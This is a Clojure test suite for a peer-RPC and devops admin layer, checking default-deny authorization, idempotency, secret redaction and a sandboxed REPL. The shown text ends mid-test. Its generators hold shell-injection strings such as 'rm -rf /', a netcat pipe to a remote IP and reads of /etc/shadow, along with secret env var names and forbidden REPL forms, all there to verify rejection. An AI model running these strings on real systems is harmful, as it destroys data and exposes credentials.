(ns bitecho.transport.peer-rpc-test
  "Canonical E2EE Peer-RPC, DevOps Admin Idempotency, PQC Grant-v1, and Sandboxed SCI REPL
   test suite (graduated from BIP-053 M1, PR 1 & PR 2)."
  (:require    [bitecho.config.flags :as flags]
               [bitecho.core.grant :as grant]
               [bitecho.crypto :as crypto]
               [bitecho.crypto.pqc :as pqc]
               [bitecho.crypto.principal :as principal]
               [bitecho.economy.puzzle-ops :as puzzle-ops]
               [bitecho.fressian :as fressian]
               [bitecho.hub.common :as hub-common]
               [bitecho.hub.dispatch :as hub-dispatch]
               [bitecho.hub.ops :as hub-ops]
               [bitecho.hub.persistence :as hub-pers]
               [bitecho.light-node.args :as args]
               [bitecho.light-node.cli :as cli]
               [bitecho.rpc.envelope-v2 :as env2]
               [bitecho.rpc.registry :as rpc-reg]
               #?(:clj [bitecho.shell.light-node :as light-node])
               [bitecho.shell.server-shared :as server-shared]
               [bitecho.test-envelope-helpers :as env2-h]
               [bitecho.transport.peer-rpc :as peer-rpc]
               [bitecho.transport.rpc :as transport-rpc]
               [bitecho.transport.sci-repl :as sci-repl]
               [clojure.string :as str]
               #?(:clj [clojure.test :refer [deftest is testing]]
                  :cljs [cljs.test :refer-macros [deftest is testing]])
               #?(:clj [clojure.test.check.clojure-test :refer [defspec]]
                  :cljs [clojure.test.check.clojure-test :refer-macros [defspec]])
               [clojure.test.check.generators :as gen]
               [clojure.test.check.properties :as prop]))

;; =============================================================================
;; Shared Peer-RPC Helpers
;; =============================================================================

(def ^:private pk-admin "302a300506032b65700321009b33a9ebd1866d6db419edabe2de9ee74c884dc86b4214f60e3a26f04cbd9cfc")
(def ^:private pk-stranger "302a300506032b6570032100aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa")
(def ^:private pk-peer2 "302a300506032b6570032100bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb")

(defn- deliver-envelopes
  ([recv-state recv-sk envs]
   (deliver-envelopes recv-state recv-sk envs {:now-ms 1000050}))
  ([recv-state recv-sk envs transport-opts]
   (reduce (fn [{:keys [state net-envelopes stdout-events]} env]
             (let [res (hub-dispatch/handle-wire-payload state (fressian/encode-wire (env2-h/upgrade-env env)) recv-sk transport-opts)]
               {:state (:state res)
                :net-envelopes (into net-envelopes (hub-common/fx-envelopes res))
                :stdout-events (into stdout-events (hub-common/fx-stdout-events res))}))
           {:state recv-state :net-envelopes [] :stdout-events []}
           envs)))

(defn- establish-e2ee-session [alice bob]
  (let [r-offer (hub-dispatch/handle-command (:state alice) {"cmd" "offer" "to" (:pk bob) "now_ms" 1000000} (:sk alice))
        sid (hub-common/fx-reply r-offer "session_id")
        d1 (deliver-envelopes (:state bob) (:sk bob) (hub-common/fx-envelopes r-offer))
        r-acc (hub-dispatch/handle-command (:state d1) {"cmd" "accept" "session_id" sid "now_ms" 1000001} (:sk bob))
        d2 (deliver-envelopes (:state r-offer) (:sk alice) (hub-common/fx-envelopes r-acc))]
    {:session-id sid :alice (assoc alice :state (:state d2)) :bob (assoc bob :state (:state r-acc))}))

(defn- mk-dsa [tag]
  (let [kp (pqc/mldsa65-keygen-deterministic (crypto/sha256 (fressian/utf8->bytes tag)))
        pid (:principal-id (principal/derive-principal-id :mldsa65 (:public-key kp)))]
    {:signer-alg :mldsa65 :signer-pk (:public-key kp) :signer-sk (:private-key kp) :principal-id pid}))

;; =============================================================================
;; 1. Generative Invariants (5 defspecs)
;; =============================================================================

(defspec ^{:doc "Empty policy denies all peers/ops, and subnet grants can NEVER escalate to :devops-admin."}
  prop-peer-rpc-default-deny-and-no-subnet-admin-escalation 60
  (prop/for-all
   [pk (gen/elements [pk-admin pk-stranger pk-peer2])
    op (gen/elements [:statusz :peer-diag :sci-eval :mealy/launch :mealy/chat :custom/op])]
   (let [r-empty (peer-rpc/authorize-peer-rpc (peer-rpc/init-peer-rpc-policy) {:authenticated-sender pk :op op})
         bad-sub-pol (peer-rpc/init-peer-rpc-policy {:enable-devops-admin? true
                                                     :subnets {"bitecho.org/dev" {:allow #{op} :sci-tier :devops-admin :require-verified-member? true}}})
         r-sub (peer-rpc/authorize-peer-rpc bad-sub-pol {:authenticated-sender pk :op op :member-subnets #{"bitecho.org/dev"}})]
     (and (false? (:ok? r-empty)) (= :peer-rpc-op-denied (:error r-empty))
          (false? (:ok? r-sub)) (= :peer-rpc-subnet-admin-forbidden (:error r-sub))))))

(defspec ^{:doc "Every :devops/* op fails closed with :devops-admin-disabled + counted :diagnose when disabled."}
  prop-devops-admin-default-off-fails-closed 50
  (prop/for-all
   [op (gen/elements [:devops/service-status :devops/service-restart :devops/portage-dry-run :devops/disk-free :devops/mem-info])
    svc (gen/elements ["bitecho-validator" "bitecho-infra" "bitecho-faucet" "bitecho-indexer"])]
   (let [payload (if (contains? #{:devops/service-status :devops/service-restart} op) {:service svc :idempotency-key "idem-1"} {})
         plan-default (peer-rpc/build-structured-devops-plan op payload)
         plan-false (peer-rpc/build-structured-devops-plan op payload {:enable-peer-devops-admin? false})
         st0 (peer-rpc/init-peer-rpc-server-state {:policy {:enable-peer-devops-admin? false :peers {pk-admin {:allow #{op} :sci-tier :devops-admin}}}})
         [st1 fx1] (peer-rpc/reduce-peer-rpc-server st0 {:type :admit-req :req-id "req-off-1" :authenticated-sender pk-admin :op op :payload payload :now-ms 1000000 :req-ts-ms 1000000})
         diag (some #(when (= :fx/diagnose (:fx/type %)) %) fx1)]
     (and (false? (:ok? plan-default)) (= :devops-admin-disabled (:error plan-default))
          (false? (:ok? plan-false)) (= :devops-admin-disabled (:error plan-false))
          (nil? (some #(when (= :execute-peer-rpc (:kind %)) %) fx1))
          (= :devops-admin-disabled (:reason diag))
          (= 1 (get-in st1 [:diagnostics :devops-admin-disabled]))
          (= :devops-admin-disabled (get-in st1 [:diagnostics :last-error]))))))

(defspec ^{:doc "Shell-injection args, traversal paths, unknown services, and unknown ops fail closed."}
  prop-devops-shell-injection-and-invalid-ops-fail-closed 60
  (prop/for-all
   [evil-arg (gen/elements ["; rm -rf /" "bitecho-infra; rm -rf /" "$(whoami)" "`id`" "../etc/passwd"
                            "bitecho-infra && cat /etc/shadow" "bitecho-validator | nc 1.2.3.4 9999"
                            "sshd" "nginx" "" "   " "bitecho-infra\nrm -rf /"])
    evil-op (gen/elements [:devops/shell :devops/exec :devops/sh :devops/reboot :devops/rm-rf :devops/custom-script])]
   (let [opts {:enable-peer-devops-admin? true}]
     (and (= :devops-arg-invalid (:error (peer-rpc/build-structured-devops-plan :devops/service-status {:service evil-arg} opts)))
          (= :devops-arg-invalid (:error (peer-rpc/build-structured-devops-plan :devops/service-restart {:service evil-arg :idempotency-key "k1"} opts)))
          (= :devops-arg-invalid (:error (peer-rpc/build-structured-devops-plan :devops/disk-free {:path evil-arg} opts)))
          (= :devops-op-not-allowed (:error (peer-rpc/build-structured-devops-plan evil-op {:cmd evil-arg} opts)))))))

(defspec ^{:doc "Command-sequence: replaying req-id invokes executor 1x, returns cached redacted response, and ring stays <= max-cap."}
  prop-devops-idempotency-replay-and-ring-bounds 50
  (prop/for-all
   [cmds (gen/vector
          (gen/hash-map
           :req-id (gen/elements ["req-1" "req-2" "req-3" "req-4" "req-5" "req-6" "req-7" "req-8" "req-9" "req-10"])
           :op (gen/elements [:devops/service-restart :devops/service-status :devops/disk-free :devops/mem-info :devops/portage-dry-run])
           :svc (gen/elements ["bitecho-validator" "bitecho-infra" "bitecho-faucet" "bitecho-indexer"])
           :peer (gen/elements [pk-admin pk-peer2]))
          5 35)]
   (let [max-cap 6
         op-set #{:devops/service-restart :devops/service-status :devops/disk-free :devops/mem-info :devops/portage-dry-run}
         init-st (peer-rpc/init-peer-rpc-server-state
                  {:max-devops-idempotency max-cap
                   :policy {:enable-peer-devops-admin? true
                            :peers {pk-admin {:allow op-set :sci-tier :devops-admin :rate-limit {:max-per-min 600}}
                                    pk-peer2 {:allow op-set :sci-tier :devops-admin :rate-limit {:max-per-min 600}}}}})]
     (:ok?
      (reduce
       (fn [{:keys [st cached-by-key ok? t]} {:keys [req-id op svc peer]}]
         (if-not ok?
           {:st st :cached-by-key cached-by-key :ok? false :t t}
           (let [payload (if (contains? #{:devops/service-status :devops/service-restart} op)
                           {:service svc :idempotency-key req-id}
                           {:idempotency-key req-id})
                 k [peer op req-id]
                 in-ring? (contains? (:devops-admin-idempotency st) k)
                 ring-full? (>= (count (:devops-admin-idempotency st)) max-cap)
                 [st1 fx1] (peer-rpc/reduce-peer-rpc-server st {:type :admit-req :req-id req-id :authenticated-sender peer :op op :payload payload :now-ms t :req-ts-ms t})
                 exec-fx (some #(when (= :execute-peer-rpc (:kind %)) %) fx1)
                 cached-fx (some #(when (= :return-cached-devops-response (:kind %)) %) fx1)
                 diag-fx (some #(when (= :fx/diagnose (:fx/type %)) %) fx1)
                 bounded? (and (<= (count (:devops-admin-idempotency st1)) max-cap)
                               (<= (count (:devops-admin-idempotency-order st1)) max-cap))]
             (cond
               in-ring?
               (let [same? (= (rpc-reg/canonical-payload-sha256 payload) (get-in st [:devops-admin-idempotency k :payload-sha256]))]
                 {:st st1 :cached-by-key cached-by-key :t (+ t 10)
                  :ok? (and bounded? (nil? exec-fx)
                            (if same?
                              (and (some? cached-fx) (true? (:duplicate? cached-fx))
                                   (= :devops-admin-idempotency-replay (:reason diag-fx))
                                   (= (get cached-by-key k) (:cached-response cached-fx)))
                              (and (nil? cached-fx) (= :rpc-idempotency-payload-mismatch (:reason diag-fx)))))})
               ring-full?
               {:st st1 :cached-by-key cached-by-key :t (+ t 10)
                :ok? (and bounded? (nil? exec-fx) (nil? cached-fx) (= :devops-idempotency-ring-full (:reason diag-fx)))}
               :else
               (let [[st2 _] (peer-rpc/reduce-peer-rpc-server st1 {:type :record-devops-response :sender peer :op op :req-id req-id :idempotency-key req-id
                                                                   :response {:ok? true :op op :output (str "executed " req-id " token=SUPERSECRET999") :privkey "deadbeef"} :now-ms (+ t 5)})
                     stored (get-in st2 [:devops-admin-idempotency k :response])]
                 {:st st2 :cached-by-key (assoc cached-by-key k stored) :t (+ t 10)
                  :ok? (and bounded? (<= (count (:devops-admin-idempotency st2)) max-cap)
                            (some? exec-fx) (nil? cached-fx) (map? stored)
                            (not (contains? stored :privkey))
                            (not (str/includes? (str (:output stored)) "SUPERSECRET999")))})))))
       {:st init-st :cached-by-key {} :ok? true :t 1000000}
       cmds)))))

(defspec ^{:doc "scrub-subprocess-env strips all secret env vars and retains only the strict allowlist."}
  prop-scrub-subprocess-env-strips-secrets 40
  (prop/for-all
   [extra (gen/map (gen/elements ["BITECHO_PASSPHRASE" "BITECHO_KEYSTORE" "KEYSTORE_PASS" "SSH_AUTH_SOCK"
                                  "AWS_SECRET_ACCESS_KEY" "CLOUDFLARE_API_TOKEN" "GOOGLE_APPLICATION_CREDENTIALS"])
                   (gen/not-empty gen/string-alphanumeric))
    inc-path? gen/boolean
    lang (gen/elements ["C.UTF-8" "en_US.UTF-8" ""])]
   (let [allowed-keys #{"PATH" "LANG" "LC_ALL" "HOME" "TERM"}
         env-in (cond-> (assoc extra "LANG" lang "HOME" "/tmp/test" "TERM" "xterm") inc-path? (assoc "PATH" "/custom/bin"))
         clean (peer-rpc/scrub-subprocess-env env-in)]
     (and (every? allowed-keys (keys clean))
          (every? #(not (contains? clean %)) (keys extra))
          (= (if inc-path? "/custom/bin" "/usr/sbin:/usr/bin:/sbin:/bin") (get clean "PATH"))))))

;; =============================================================================
;; 2. Policy Allowlist, Server Reducer, DevOps Argv & Sandboxed SCI REPL
;; =============================================================================

(deftest peer-rpc-policy-reducer-devops-argv-and-sci-repl-test
  (testing "Op-extensible allowlist, sender binding, :devops-admin opt-in, server reducer anti-replay/rate-limit/audit"
    (let [pol (peer-rpc/init-peer-rpc-policy {:peers {pk-admin {:allow #{:peer-diag :sci-eval :mealy/launch :mealy/chat} :sci-tier :browser-diag}}})
          val-mealy (peer-rpc/validate-peer-rpc-req (peer-rpc/make-peer-rpc-req "req-m1" :mealy/launch {:agent "greeter"} {:app-id "mealy-ui" :app-origin "pubkey://abc/index.html" :capability-scope :mealy-only}))
          pol-off (peer-rpc/init-peer-rpc-policy {:enable-devops-admin? false :peers {pk-admin {:allow #{:sci-eval} :sci-tier :devops-admin}}})
          pol-on (peer-rpc/init-peer-rpc-policy {:enable-devops-admin? true :peers {pk-admin {:allow #{:sci-eval} :sci-tier :devops-admin :expires-epoch 500}}})
          t0 1797754000000
          st0 (peer-rpc/init-peer-rpc-server-state {:policy {:peers {pk-admin {:allow #{:sci-eval :peer-diag} :sci-tier :browser-diag :rate-limit {:max-per-min 2}}}}})
          [st1 fx1] (peer-rpc/reduce-peer-rpc-server st0 {:type :admit-req :req-id "r1" :authenticated-sender pk-admin :op :sci-eval :now-ms t0 :req-ts-ms t0 :expr "(repl/epoch)"})
          [st2 fx2] (peer-rpc/reduce-peer-rpc-server st1 {:type :admit-req :req-id "r1" :authenticated-sender pk-admin :op :sci-eval :now-ms (+ t0 1000) :req-ts-ms t0 :expr "passphrase=super-secret-xyz (repl/epoch)"})
          [st3 fx3] (peer-rpc/reduce-peer-rpc-server st2 {:type :admit-req :req-id "r2" :authenticated-sender pk-admin :op :sci-eval :now-ms (+ t0 2000) :req-ts-ms (- t0 600000)})
          [st4 fx4] (peer-rpc/reduce-peer-rpc-server st3 {:type :admit-req :req-id "r3" :authenticated-sender pk-admin :op :peer-diag :now-ms (+ t0 3000) :req-ts-ms (+ t0 3000)})
          [st5 fx5] (peer-rpc/reduce-peer-rpc-server st4 {:type :admit-req :req-id "r4" :authenticated-sender pk-admin :op :peer-diag :now-ms (+ t0 4000) :req-ts-ms (+ t0 4000)})
          [gt1 _] (peer-rpc/reduce-peer-rpc-server (peer-rpc/init-peer-rpc-server-state) {:type :grant-peer :peer pk-admin :allow #{:sci-eval} :sci-tier :browser-diag :ttl-ms 60000 :now-ms t0})
          [gt2 _] (peer-rpc/reduce-peer-rpc-server gt1 {:type :revoke-peer :peer pk-admin})
          st-aud (first (peer-rpc/reduce-peer-rpc-server (peer-rpc/init-peer-rpc-server-state {:max-rate-peers 16}) {:type :grant-peer :peer "aa11" :allow #{:status} :rate-limit {:max-per-min 1}}))
          base-aud {:type :admit-req :authenticated-sender "aa11" :op :status :now-ms 1000000 :app-origin "https://app.bitecho.org" :capability-scope "diag:read"}
          [_ fxa-stale] (peer-rpc/reduce-peer-rpc-server st-aud (assoc base-aud :req-id "r-stale" :req-ts-ms 1))
          [sta1 _] (peer-rpc/reduce-peer-rpc-server st-aud (assoc base-aud :req-id "r-ok" :req-ts-ms 1000000))
          [_ fxa-rep] (peer-rpc/reduce-peer-rpc-server sta1 (assoc base-aud :req-id "r-ok" :req-ts-ms 1000000))
          [_ fxa-rl] (peer-rpc/reduce-peer-rpc-server sta1 (assoc base-aud :req-id "r-rl" :req-ts-ms 1000000))]
      (is (and (and (= :mealy/launch (:op (peer-rpc/authorize-peer-rpc pol {:authenticated-sender pk-admin :op :mealy/launch})))
                    (= :mealy/chat (:op (peer-rpc/authorize-peer-rpc pol {:authenticated-sender pk-admin :op "mealy/chat"})))
                    (= :peer-rpc-sender-mismatch (:error (peer-rpc/authorize-peer-rpc pol {:authenticated-sender pk-stranger :inner-sender pk-admin :op :peer-diag})))
                    (= :peer-rpc-unauthenticated (:error (peer-rpc/authorize-peer-rpc pol {:authenticated-sender nil :op :peer-diag})))
                    (= [true "mealy-ui" "pubkey://abc/index.html"] [(:ok? val-mealy) (get-in val-mealy [:req :app-id]) (get-in val-mealy [:req :app-origin])])
                    (= :peer-rpc-devops-admin-disabled (:error (peer-rpc/authorize-peer-rpc pol-off {:authenticated-sender pk-admin :op :sci-eval})))
                    (= :devops-admin (:sci-tier (peer-rpc/authorize-peer-rpc pol-on {:authenticated-sender pk-admin :op :sci-eval :current-epoch 400})))
                    (= :peer-rpc-grant-expired (:error (peer-rpc/authorize-peer-rpc pol-on {:authenticated-sender pk-admin :op :sci-eval :current-epoch 501}))))
               (= [:execute-peer-rpc :peer-rpc-replay-detected :peer-rpc-stale-timestamp :execute-peer-rpc :peer-rpc-rate-limited]
                  [(:kind (first fx1)) (:reason (first fx2)) (:reason (first fx3)) (:kind (first fx4)) (:reason (first fx5))])
               (and (not (str/includes? (str (get-in (second fx2) [:record :expr-preview])) "super-secret-xyz"))
                    (= [2 2 1] [(get-in st5 [:diagnostics :allowed]) (get-in st5 [:diagnostics :replayed]) (get-in st5 [:diagnostics :rate-limited])])
                    (= :execute-peer-rpc (:kind (first (second (peer-rpc/reduce-peer-rpc-server gt1 {:type :admit-req :req-id "g1" :authenticated-sender pk-admin :op :sci-eval :now-ms (+ t0 5000)})))))
                    (= :peer-rpc-grant-expired (:reason (first (second (peer-rpc/reduce-peer-rpc-server gt1 {:type :admit-req :req-id "g2" :authenticated-sender pk-admin :op :sci-eval :now-ms (+ t0 61000)})))))
                    (= :peer-rpc-op-denied (:reason (first (second (peer-rpc/reduce-peer-rpc-server gt2 {:type :admit-req :req-id "g3" :authenticated-sender pk-admin :op :sci-eval :now-ms (+ t0 6000)}))))))))
      (doseq [fx [fxa-stale fxa-rep fxa-rl]]
        (let [rec (some #(when (= :audit (:kind %)) (:record %)) fx)]
          (is (= ["https://app.bitecho.org" "diag:read"] [(:app-origin rec) (:capability-scope rec)]))))))

  (testing "Closed devops plans, argv builders, idempotency ring & v2 wire framing"
    (is (and (= ["bitecho-validator" "status"] (:argv (peer-rpc/build-structured-devops-plan :devops/service-status {:service "bitecho-validator"} {:enable-peer-devops-admin? true})))
             (= ["bitecho-faucet" "restart"] (:argv (peer-rpc/build-structured-devops-plan :devops/service-restart {:service "bitecho-faucet" :idempotency-key "idem-1"} {:enable-peer-devops-admin? true})))
             (= ["emerge" "-upDN" "--getbinpkgonly" "@world"] (:cmd-argv (peer-rpc/build-structured-devops-plan :devops/portage-dry-run {} {:enable-peer-devops-admin? true})))
             (= ["df" "-h"] (:cmd-argv (peer-rpc/build-structured-devops-plan :devops/disk-free {} {:enable-peer-devops-admin? true})))
             (= ["free" "-m"] (:cmd-argv (peer-rpc/build-structured-devops-plan :devops/mem-info {} {:enable-peer-devops-admin? true})))
             (= :devops-idempotency-key-required (:error (peer-rpc/build-structured-devops-plan :devops/service-restart {:service "bitecho-indexer"} {:enable-peer-devops-admin? true})))
             (false? (:ok? (peer-rpc/validate-devops-admin-op {:verb :service-restart :service "sshd" :idempotency-key "k1"})))
             (false? (:ok? (peer-rpc/validate-devops-admin-op {:verb :service-restart :service "bitecho-infra"})))
             (= ["/sbin/rc-service" "bitecho-infra" "restart"] (:argv (peer-rpc/validate-devops-admin-op {:verb :service-restart :service "bitecho-infra" :idempotency-key "k1"})))
             (= ["/usr/bin/emerge" "--pretend" "--update" "--deep" "--newuse" "@world"] (:argv (peer-rpc/validate-devops-admin-op {:verb :gentoo-emerge-update})))
             (false? (:ok? (peer-rpc/validate-devops-admin-op {:verb :gentoo-emerge-update :dry-run? false})))
             (false? (:ok? (peer-rpc/validate-devops-admin-op {:verb :gentoo-emerge-update :target "; rm -rf /"})))
             (= ["/sbin/rc-service" ["bitecho-infra" "restart"]] ((juxt :bin :argv) (peer-rpc/build-devops-admin-argv {:verb :service-restart :service "bitecho-infra" :idempotency-key "idem-1"})))
             (= "/usr/bin/emerge" (:bin (peer-rpc/build-devops-admin-argv {:verb :gentoo-emerge-check :idempotency-key "idem-2"})))
             (= :devops-admin-service-not-allowed (:error (peer-rpc/build-devops-admin-argv {:verb :service-restart :service "bitecho-infra; rm -rf /" :idempotency-key "idem-3"})))
             (= ["--update" "--deep" "--newuse" "--pretend" "@world"] (:argv (peer-rpc/build-devops-admin-argv {:verb :gentoo-emerge-update :dry-run? true :target "@world"})))
             (= ["--update" "--deep" "--newuse" "net-libs/nodejs"] (:argv (peer-rpc/build-devops-admin-argv {:verb :gentoo-emerge-update :dry-run? false :target "net-libs/nodejs" :idempotency-key "emerge-1"})))
             (= :devops-admin-idempotency-key-required (:error (peer-rpc/build-devops-admin-argv {:verb :gentoo-emerge-update :dry-run? false :target "@world"})))))
    (let [decoded (peer-rpc/decode-peer-rpc-v2-bytes (peer-rpc/encode-peer-rpc-v2-bytes {:bitecho/type :peer-rpc-req :req-id "req-1" :op :status :ts-ms 12345 :payload {}}))
          [st-miss r-miss] (peer-rpc/check-and-record-devops-idempotency (peer-rpc/init-peer-rpc-server-state {:max-devops-idempotency 3}) "   " :devops/service-restart 1000 {:peer pk-admin})
          [st1 _] (peer-rpc/check-and-record-devops-idempotency (peer-rpc/init-peer-rpc-server-state {:max-devops-idempotency 3}) "k1" :devops/service-restart 1001 {:peer pk-admin})
          [st1r _] (peer-rpc/record-devops-idempotency-response st1 "k1" :devops/service-restart {:ok? true :output "done secret=LEAKME"} 1002 {:peer pk-admin})
          [_ r1-dup] (peer-rpc/check-and-record-devops-idempotency st1r "k1" :devops/service-restart 1003 {:peer pk-admin})
          [st2 _] (peer-rpc/check-and-record-devops-idempotency st1r "k2" :devops/service-restart 1004 {:peer pk-admin})
          [st3 _] (peer-rpc/check-and-record-devops-idempotency st2 "k3" :devops/service-restart 1005 {:peer pk-admin})
          [st4 r4] (peer-rpc/check-and-record-devops-idempotency st3 "k4" :devops/service-restart 1006 {:peer pk-admin})]
      (is (and (= [:peer-rpc-req "req-1" :status 12345] [(:bitecho/type decoded) (:req-id decoded) (:op decoded) (:ts-ms decoded)])
               (= [nil nil] (mapv peer-rpc/decode-peer-rpc-v2-bytes ["Hello normal chat message!" "BPR1:{:not-a-valid-type true}"]))
               (= [:devops-idempotency-key-required 1] [(:error r-miss) (get-in st-miss [:diagnostics :devops-idempotency-key-required])])
               (true? (:duplicate? r1-dup))
               (not (str/includes? (str (get-in r1-dup [:cached-response :output])) "LEAKME"))))
      (is (= [3 :devops-idempotency-ring-full] [(count (:devops-admin-idempotency st4)) (:error r4)]))))

  (testing "Sandboxed SCI REPL: forbidden symbols, snapshot redaction, step/output bounds & unloaded fail-closed"
    (doseq [evil ["(loop [] (recur))" "(while true 1)" "(doall (iterate inc 0))" "(repeat 1)"
                  "(eval '(+ 1 2))" "(js/eval \"1+1\")" "(System/exit 1)" "(def x 1)" "(fn [x] x)"
                  "(dotimes [i 100] i)" "(doseq [x (range 100)] (+ x 1))" "(dorun (range 100))"
                  "(doall (range 100))" "(lazy-seq (cons 1 nil))" "(for [x [1 2 3]] (* x x))"
                  "(letfn [(f [n] (f n))] (f 1))" "(range 1000000000)" "(reductions + [1 2 3])" "(tree-seq coll? seq [[1]])"
                  "(java.lang.Runtime/getRuntime)" "(js/process.exit 1)" "(fn* [x] x)" "(future 1)" "(agent 0)"
                  "(pmap inc [1 2])" "(pcalls (fn [] 1))" "(pvalues 1 2)" "(re-find #\"a\" \"abc\")" "(re-matches #\"a\" \"a\")"
                  "(re-seq #\"a\" \"aaa\")" "(re-pattern \"a\")" "(apply + [1 2])" "(comp inc inc)" "(partial + 1)"
                  "(memoize inc)" "(delay 1)" "(force 1)" "(bigint 1)" "(bigdec 1)" "(read-string \"1\")" "(volatile! 1)" "(vswap! x inc)"]]
      (is (false? (:ok? (sci-repl/eval-repl {:expr evil :tier :readonly :snapshot {:epoch 1}}))) (str "Must reject: " evil)))
    (let [dirty-snap {:epoch 316999 :version "0.23.28" :status {:connected true} :webrtc-stats {:open-peers 6}
                      :privkey-bytes "deadbeef" :seed-hex "0123" :kem-member-keys {:x25519-priv "secret-x25519"}
                      :ratchet {:root-key "secret-rk"} :passphrase "my-pass" :control-token "tok-123" :token "t1" "token" "t2"}
          clean (peer-rpc/sanitize-repl-snapshot dirty-snap)
          r-ro (puzzle-ops/eval-repl {:expr "{:ep (repl/epoch) :st (repl/status) :help (repl/help)}" :tier :readonly :snapshot dirty-snap})
          r-browser (puzzle-ops/eval-repl {:expr "(repl/webrtc-stats)" :tier :browser-diag :snapshot dirty-snap})
          r-step (sci-repl/eval-repl {:expr (str "[" (str/join " " (repeat 15 "(repl/epoch)")) "]") :tier :readonly :snapshot {:epoch 7} :bounds {:max-steps 10}})
          r-log (sci-repl/eval-repl {:expr "(repl/log-tail 50)" :tier :devops-ro :snapshot {} :bounds {:max-output-bytes 1024}
                                     :host-ops {:log-tail (fn [_] (apply str (repeat 2000 "token=SUPERSECRET1234567890 line ")))}})]
      (is (and (every? #(not (contains? clean %)) [:token "token" :control-token :passphrase :privkey-bytes])
               (= 316999 (get-in r-ro [:result :ep]))
               (not (str/includes? (:result-str r-ro) "secret-x25519"))
               (= {:open-peers 6} (:result r-browser))
               (false? (:ok? (puzzle-ops/eval-repl {:expr "(repl/webrtc-stats)" :tier :readonly :snapshot dirty-snap})))
               (= :sci-eval-step-limit (:error r-step))))
      (is (and (true? (:ok? r-log)) (<= (count (:result-str r-log)) 1024) (not (str/includes? (:result-str r-log) "SUPERSECRET1234567890")))))
    (binding [puzzle-ops/*disable-auto-clj-sci* true]
      (is (= :sci-runtime-not-loaded (:error (puzzle-ops/eval-repl {:expr "(repl/epoch)" :tier :readonly :snapshot {:epoch 1}})))))))

;; =============================================================================
;; 3. Live E2EE Peer-RPC, DevOps Replay & CLI/Flags/Statusz Parity
;; =============================================================================

(deftest e2ee-peer-rpc-devops-replay-and-cli-parity-test
  (testing "Live E2EE session: default-deny, grant/status/repl/loop/mealy/revoke, unsolicited drop, trusted clock & Sans-IO"
    (let [{:keys [session-id alice bob]} (establish-e2ee-session (env2-h/make-peer-node 41 100) (env2-h/make-peer-node 42 100))
          r-deny (hub-dispatch/handle-command (:state alice) {"cmd" "rpc" "session_id" session-id "op" "status" "req_id" "req-deny-1" "now_ms" 1000010} (:sk alice))
          b-deny (deliver-envelopes (:state bob) (:sk bob) (hub-common/fx-envelopes r-deny))
          a-deny (deliver-envelopes (:state r-deny) (:sk alice) (hub-common/fx-envelopes b-deny))
          b-grant (hub-dispatch/handle-command (:state bob) {"cmd" "rpc-policy" "peer" (:pk alice) "allow" "status,sci-eval,mealy/spawn" "tier" "readonly" "now_ms" 1000020} (:sk bob))
          r-stat (hub-dispatch/handle-command (:state alice) {"cmd" "rpc" "session_id" session-id "op" "status" "req_id" "req-status-1" "now_ms" 1000030} (:sk alice))
          b1 (deliver-envelopes (:state b-grant) (:sk bob) (hub-common/fx-envelopes r-stat))
          a1 (deliver-envelopes (:state r-stat) (:sk alice) (hub-common/fx-envelopes b1))
          r-repl (hub-dispatch/handle-command (:state a1) {"cmd" "repl" "session_id" session-id "expr" "(+ 23 (repl/epoch))" "req_id" "req-repl-1" "now_ms" 1000040} (:sk alice))
          b2 (deliver-envelopes (:state b1) (:sk bob) (hub-common/fx-envelopes r-repl))
          a2 (deliver-envelopes (:state r-repl) (:sk alice) (hub-common/fx-envelopes b2))
          r-loop (hub-dispatch/handle-command (:state a2) {"cmd" "repl" "session_id" session-id "expr" "(dotimes [i 1000000000] i)" "req_id" "req-loop-1" "now_ms" 1000050} (:sk alice))
          b3 (deliver-envelopes (:state b2) (:sk bob) (hub-common/fx-envelopes r-loop))
          a3 (deliver-envelopes (:state r-loop) (:sk alice) (hub-common/fx-envelopes b3))
          r-mealy (hub-dispatch/handle-command (:state a3) {"cmd" "rpc" "session_id" session-id "op" "mealy/spawn" "payload" "{:agent \"demo\"}" "req_id" "req-mealy-1" "now_ms" 1000060} (:sk alice))
          b4 (deliver-envelopes (:state b3) (:sk bob) (hub-common/fx-envelopes r-mealy))
          b-resp (hub-dispatch/handle-command (:state b4) {"cmd" "rpc-respond" "session_id" session-id "req_id" "req-mealy-1" "op" "mealy/spawn" "ok" true "result" {:spawned true :agent "demo"} "now_ms" 1000065} (:sk bob))
          a4 (deliver-envelopes (:state r-mealy) (:sk alice) (hub-common/fx-envelopes b-resp))
          b-rev (hub-dispatch/handle-command (:state b-resp) {"cmd" "rpc-policy" "peer" (:pk alice) "revoke" true} (:sk bob))
          r-after (hub-dispatch/handle-command (:state a4) {"cmd" "rpc" "session_id" session-id "op" "status" "req_id" "req-after-revoke" "now_ms" 1000070} (:sk alice))
          b5 (deliver-envelopes (:state b-rev) (:sk bob) (hub-common/fx-envelopes r-after))
          a5 (deliver-envelopes (:state r-after) (:sk alice) (hub-common/fx-envelopes b5))
          unsol (hub-dispatch/handle-command (:state bob) {"cmd" "rpc-respond" "session_id" session-id "req_id" "req-never-sent" "op" "status" "ok" true "result" {:spoofed true} "now_ms" 1000080} (:sk bob))
          a-unsol (deliver-envelopes (:state alice) (:sk alice) (hub-common/fx-envelopes unsol))
          b-ttl (hub-dispatch/handle-command (:state bob) {"cmd" "rpc-policy" "peer" (:pk alice) "allow" "status" "ttl_ms" 1000 "now_ms" 1000000} (:sk bob))
          r-exp (hub-dispatch/handle-command (:state alice) {"cmd" "rpc" "session_id" session-id "op" "status" "req_id" "req-exp-bypass" "now_ms" 1000500} (:sk alice))
          b-exp (deliver-envelopes (:state b-ttl) (:sk bob) (hub-common/fx-envelopes r-exp) {:now-ms 999999999})
          a-exp (deliver-envelopes (:state r-exp) (:sk alice) (hub-common/fx-envelopes b-exp) {:now-ms 1000510})
          b-no-ttl (hub-dispatch/handle-command (:state b-exp) {"cmd" "rpc-policy" "peer" (:pk alice) "allow" "status" "now_ms" 1000000} (:sk bob))
          r-stale (hub-dispatch/handle-command (assoc (:state a-exp) :epoch 0 :finalized-epoch 0) {"cmd" "rpc" "session_id" session-id "op" "status" "req_id" "req-stale-ts" "now_ms" 1000000} (:sk alice))
          b-stale (deliver-envelopes (:state b-no-ttl) (:sk bob) (hub-common/fx-envelopes r-stale) {:now-ms 2000000})
